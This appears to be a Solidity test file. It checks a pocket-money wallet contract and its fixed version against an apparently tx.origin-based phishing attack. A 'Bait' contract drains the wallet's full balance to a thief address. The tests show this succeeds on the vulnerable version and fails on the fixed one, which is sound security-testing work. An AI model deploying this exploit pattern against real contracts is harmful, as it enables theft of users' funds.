// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {BzPocketMoney} from "../src/BzPocketMoney.sol";
import {BzPocketMoneyFixed} from "../src/BzPocketMoneyFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface I { function give(address payable, uint256) external; }
contract Bait { function claim(I w, address payable t) external { w.give(t, address(w).balance); } }
contract Blitz_V02_Test {
    address parent = address(0x0A11); address payable thief = payable(address(0xBAD));
    function _d(bool f) internal returns (I w) { vm.prank(parent, parent); w = f ? I(address(new BzPocketMoneyFixed())) : I(address(new BzPocketMoney())); vm.deal(address(w), 3 ether); }
    function ex(I w) external { Bait b = new Bait(); vm.prank(parent, parent); b.claim(w, thief); }
    function test_exploitWorksOnVulnerable() public { I w = _d(false); this.ex(w); require(thief.balance == 3 ether, "phished"); }
    function test_exploitFailsOnFixed() public { I w = _d(true); bool ok; try this.ex(w) { ok = true; } catch {} require(!ok && thief.balance == 0, "safe"); }
    function _n(I w) internal { address payable kid = payable(address(0xC1D)); vm.prank(parent, parent); w.give(kid, 1 ether); require(kid.balance == 1 ether, "given"); }
    function test_normalUseVulnerable() public { _n(_d(false)); }
    function test_normalUseFixed() public { _n(_d(true)); }
}
